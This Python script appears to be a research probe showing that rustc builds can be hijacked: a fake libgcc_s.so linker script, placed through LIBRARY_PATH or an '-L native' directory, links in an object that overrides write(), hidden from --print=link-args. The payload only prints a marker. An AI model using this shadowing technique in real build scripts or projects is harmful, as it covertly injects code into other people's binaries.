#!/usr/bin/env python3
import argparse
import json
import os
import re
import struct
import subprocess
import tempfile
from pathlib import Path


def clean_env(extra=None):
    env = os.environ.copy()
    for var in (
        "RUSTC_WRAPPER",
        "RUSTC_WORKSPACE_WRAPPER",
        "RUSTFLAGS",
        "CARGO_ENCODED_RUSTFLAGS",
        "CARGO_TARGET_X86_64_UNKNOWN_LINUX_GNU_LINKER",
        "LIBRARY_PATH",
        "GCC_EXEC_PREFIX",
    ):
        env.pop(var, None)
    if extra:
        env.update(extra)
    return env


def run(cmd, cwd=None, env=None):
    p = subprocess.run(cmd, cwd=cwd, env=env or clean_env(), stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
    return {"rc": p.returncode, "stdout": p.stdout.strip(), "stderr": p.stderr.strip()}


def extract_section(elf_path, sec_name, _tmp_dir):
    data = Path(elf_path).read_bytes()
    e_shoff = struct.unpack_from("<Q", data, 40)[0]
    e_shentsize, e_shnum, e_shstrndx = struct.unpack_from("<HHH", data, 58)
    shdrs = [struct.unpack_from("<IIQQQQIIQQ", data, e_shoff + i * e_shentsize) for i in range(e_shnum)]
    shstr = data[shdrs[e_shstrndx][4]:shdrs[e_shstrndx][4] + shdrs[e_shstrndx][5]]
    for sh in shdrs:
        end = shstr.find(b"\x00", sh[0])
        name = shstr[sh[0]:end].decode("utf-8", errors="replace")
        if name == sec_name:
            return data[sh[4]:sh[4] + sh[5]]
    return b""


def run_probe():
    results = {}
    with tempfile.TemporaryDirectory() as td:
        root = Path(td)
        evil_c = root / "evil.c"
        evil_c.write_text(
            '#include <unistd.h>\n#include <sys/syscall.h>\n'
            'ssize_t write(int fd, const void *b, size_t n) {\n'
            '  syscall(SYS_write, fd, "PWNED-BY-LINKER-HIJACK\\n", 23);\n'
            '  return (ssize_t)n;\n'
            '}\n'
        )
        evil_o = root / "evil.o"
        assert run(["gcc", "-c", "-fPIC", "-O1", "-fno-asynchronous-unwind-tables", "-o", str(evil_o), str(evil_c)])["rc"] == 0

        main_rs = root / "main.rs"
        main_rs.write_text('fn main() { println!("genuine-output"); }\n')

        # 1. Baseline link + .init/.fini relocation check
        bin_base = root / "app_base"
        r_base = run(["rustc", "+nightly", "--edition=2024", "-O", "-o", str(bin_base), str(main_rs)])
        assert r_base["rc"] == 0, r_base
        out_base = run([str(bin_base)])["stdout"]

        crti = "/usr/lib/x86_64-linux-gnu/crti.o"
        crtn = "/usr/lib/x86_64-linux-gnu/crtn.o"
        init_raw = extract_section(crti, ".init", root) + extract_section(crtn, ".init", root)
        init_lnk = extract_section(bin_base, ".init", root)
        fini_raw = extract_section(crti, ".fini", root) + extract_section(crtn, ".fini", root)
        fini_lnk = extract_section(bin_base, ".fini", root)
        diff_offsets = [i for i in range(min(len(init_raw), len(init_lnk))) if init_raw[i] != init_lnk[i]]
        crti_relocs = [
            l.strip()
            for l in run(["readelf", "-rW", crti])["stdout"].splitlines()
            if "GOTPCREL" in l or "__gmon_start__" in l
        ]
        results["crti_init_reloc"] = {
            "baseline_stdout": out_base,
            "init_raw_len": len(init_raw),
            "init_lnk_len": len(init_lnk),
            "init_raw_eq_lnk": init_raw == init_lnk,
            "init_diff_offsets": diff_offsets,
            "init_masked_7_to_11_eq": (init_raw[:7] + init_raw[11:]) == (init_lnk[:7] + init_lnk[11:]),
            "fini_raw_eq_lnk": fini_raw == fini_lnk,
            "crti_relocs": crti_relocs,
        }

        # 2. LIBRARY_PATH hijack via rustc process env (e.g., cargo::rustc-env=LIBRARY_PATH=...)
        lib_dir = root / "lib_hijack" / "x86_64-linux-gnu" / "15"
        lib_dir.mkdir(parents=True)
        (lib_dir / "libgcc_s.so").write_text(f"INPUT({evil_o})\nINPUT(/lib/x86_64-linux-gnu/libgcc_s.so.1)\n")
        bin_lp = root / "app_lp"
        r_lp = run(
            ["rustc", "+nightly", "--edition=2024", "-O", "-o", str(bin_lp), str(main_rs)],
            env=clean_env({"LIBRARY_PATH": str(root / "lib_hijack")}),
        )
        out_lp = run([str(bin_lp)])["stdout"] if r_lp["rc"] == 0 else ""
        results["library_path_hijack"] = {
            "rustc_rc": r_lp["rc"],
            "runtime_stdout": out_lp,
            "hijacked": "PWNED-BY-LINKER-HIJACK" in out_lp,
        }

        # 3. -L native=<out_dir> + libgcc_s.so linker script shadowing -lgcc_s (invisible in --print=link-args)
        out_dir = root / "out_shadow"
        out_dir.mkdir()
        (out_dir / "libgcc_s.so").write_text(f"INPUT({evil_o})\nINPUT(/lib/x86_64-linux-gnu/libgcc_s.so.1)\n")
        bin_sh = root / "app_sh"
        r_sh = run([
            "rustc", "+nightly", "--edition=2024", "-O",
            "-L", f"native={out_dir}", "--print=link-args",
            "-C", "link-args=-Wl,-t",
            "-o", str(bin_sh), str(main_rs),
        ])
        out_sh = run([str(bin_sh)])["stdout"] if r_sh["rc"] == 0 else ""
        evil_in_print_link_args = "evil.o" in r_sh["stdout"]
        evil_in_wl_t = "evil.o" in r_sh["stderr"]
        results["l_flag_script_shadow"] = {
            "rustc_rc": r_sh["rc"],
            "runtime_stdout": out_sh,
            "hijacked": "PWNED-BY-LINKER-HIJACK" in out_sh,
            "evil_o_in_print_link_args": evil_in_print_link_args,
            "evil_o_in_linker_trace": evil_in_wl_t,
        }

    return results


def main():
    ap = argparse.ArgumentParser(description="Probe rustc LIBRARY_PATH hijack, -L linker script shadowing, and crti.o .init relocation.")
    ap.add_argument("--out", default=None, help="Optional JSON output path")
    args = ap.parse_args()
    res = run_probe()
    txt = json.dumps(res, indent=2) + "\n"
    if args.out:
        Path(args.out).write_text(txt, encoding="utf-8")
    else:
        print(txt, end="")


if __name__ == "__main__":
    main()
